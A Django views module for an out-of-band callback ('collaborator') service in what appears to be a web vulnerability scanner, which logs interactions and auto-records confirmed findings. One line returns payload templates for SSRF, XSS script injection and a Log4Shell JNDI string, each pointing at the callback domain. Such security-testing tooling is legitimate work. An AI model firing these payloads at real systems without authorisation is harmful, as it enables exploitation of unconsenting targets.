from django.shortcuts import render
from django.http import JsonResponse, HttpResponse
from django.views.decorators.csrf import csrf_exempt
from django.utils import timezone
import uuid, json
from .models import CollaboratorServer, CollaboratorPayload, Interaction

def get_default_server():
    s,_ = CollaboratorServer.objects.get_or_create(domain="oob.megido.local", defaults={"is_active": True})
    return s

@csrf_exempt
def create_payload(request):
    try: data = json.loads(request.body) if request.body else {}
    except: data = {}
    scan_id = data.get('scan_id')
    vuln_type = data.get('vuln_type','ssrf')
    url = data.get('url',''); param = data.get('parameter','')
    server = get_default_server()
    token = uuid.uuid4().hex[:16]
    p = CollaboratorPayload.objects.create(server=server, token=token, scan_id_ref=scan_id, vuln_type=vuln_type, url=url, parameter=param)
    if scan_id:
        try: p.scan_id = int(scan_id); p.save()
        except: pass
    d = p.oob_domain
    return JsonResponse({"id": p.id, "server_id": str(server.id), "token": token, "payload": d, "domain": d, "dns": d, "http": f"http://{d}", "http_url": f"http://{d}", "poll_url": f"/collaborator/api/poll/{token}/", "oob_templates": {"ssrf": f"http://{d}", "xss": f"\"><script src=\"http://{d}\"></script>", "log4shell": f"${{jndi:ldap://{d}/a}}"}})

@csrf_exempt
def poll_payload(request, server_id=None, token=None):
    if not token: token = server_id
    payload = CollaboratorPayload.objects.filter(token=token).first()
    if not payload: return JsonResponse({"hits": [], "count": 0})
    interactions = Interaction.objects.filter(payload=payload).order_by('-timestamp')[:50]
    hits = [{"id": i.id, "type": i.interaction_type, "ip": str(i.source_ip), "timestamp": i.timestamp.isoformat(), "method": i.http_method, "path": i.http_path, "raw": i.raw_data[:1000]} for i in interactions]
    return JsonResponse({"hits": hits, "count": payload.hit_count, "token": token, "is_triggered": payload.hit_count>0})

def list_hits(request):
    hits = Interaction.objects.order_by('-timestamp')[:100]
    data = [{"token": h.payload.token if h.payload else "unknown", "host": h.dns_query_name or h.http_path, "method": h.http_method, "ip": str(h.source_ip), "time": h.timestamp.isoformat()} for h in hits]
    return JsonResponse({"hits": data, "count": len(data)})

@csrf_exempt
def collaborator_catch(request):
    host = request.get_host().split(':')[0].lower()
    path = request.path
    client_ip = request.META.get('REMOTE_ADDR')
    if path.startswith('/collaborator/dashboard') or path.startswith('/collaborator/api/servers') or path.startswith('/collaborator/api/hits'):
        if path in ['/collaborator/','/collaborator/dashboard/','/collaborator/dashboard','/collaborator']:
            all_payloads = CollaboratorPayload.objects.order_by('-created_at')[:20]
            recent_hits = Interaction.objects.order_by('-timestamp')[:100]
            return render(request, 'collaborator/dashboard.html', {"hits": recent_hits, "count": Interaction.objects.count(), "servers": all_payloads})
    token = host.split('.')[0] if '.' in host else None
    payload = CollaboratorPayload.objects.filter(token=token).first() if token else None
    server = payload.server if payload else get_default_server()
    interaction = Interaction.objects.create(server=server, payload=payload, interaction_type='http', source_ip=client_ip, http_method=request.method, http_path=path, http_headers=str(dict(request.headers)), http_body=request.body.decode('utf-8', errors='ignore')[:5000] if request.body else '', raw_data=f"Host: {host}\nPath: {path}\nMethod: {request.method}\nIP: {client_ip}\nHeaders: {dict(request.headers)}", dns_query_name=host)
    if payload:
        payload.hit_count += 1
        payload.last_hit = timezone.now()
        payload.save()
        if payload.scan_id_ref or payload.scan_id:
            try:
                from scanner.models import Vulnerability
                sid = payload.scan_id_ref or payload.scan_id
                if not Vulnerability.objects.filter(scan_id=sid, evidence__contains=payload.token).exists():
                    Vulnerability.objects.create(scan_id=sid, vulnerability_type=payload.vuln_type if payload.vuln_type in ['xss','sqli','ssrf','xxe','rce','lfi'] else 'ssrf', severity='critical' if payload.vuln_type in ['ssrf','rce'] else 'high', url=payload.url or f"http://{host}", parameter=payload.parameter or "OOB", description=f"OOB {payload.vuln_type.upper()} CONFIRMED via collaborator callback from {client_ip}. Token {payload.token} triggered.", evidence=f"Collaborator Interaction:\n{interaction.raw_data}\n\nPayload: http://{payload.oob_domain}\nTime: {interaction.timestamp}", remediation=f"Validate and sanitize {payload.parameter} to prevent {payload.vuln_type}", confidence_score=1.0, verified=True, risk_score=95.0)
            except Exception as e: print(f"Failed auto-create vuln: {e}")
    return HttpResponse("OK")

def list_servers(request):
    payloads = CollaboratorPayload.objects.order_by('-created_at')[:50]
    data = [{"id": p.id, "token": p.token, "domain": p.oob_domain, "hits": p.hit_count, "scan_id": p.scan_id_ref, "vuln_type": p.vuln_type} for p in payloads]
    return JsonResponse(data, safe=False)

def server_interactions(request, server_id):
    payload = CollaboratorPayload.objects.filter(token=server_id).first() or CollaboratorPayload.objects.filter(id=server_id).first()
    if not payload: return JsonResponse([], safe=False)
    hits = Interaction.objects.filter(payload=payload).order_by('-timestamp')[:100]
    return JsonResponse([{"id": h.id, "ip": str(h.source_ip), "time": h.timestamp.isoformat(), "path": h.http_path} for h in hits], safe=False)

def server_interactions_poll(request, server_id): return server_interactions(request, server_id)

@csrf_exempt
def clear_interactions(request, server_id):
    payload = CollaboratorPayload.objects.filter(token=server_id).first()
    if payload:
        Interaction.objects.filter(payload=payload).delete()
        payload.hit_count=0; payload.save()
    return JsonResponse({"ok": True})

dashboard = collaborator_catch
index = collaborator_catch
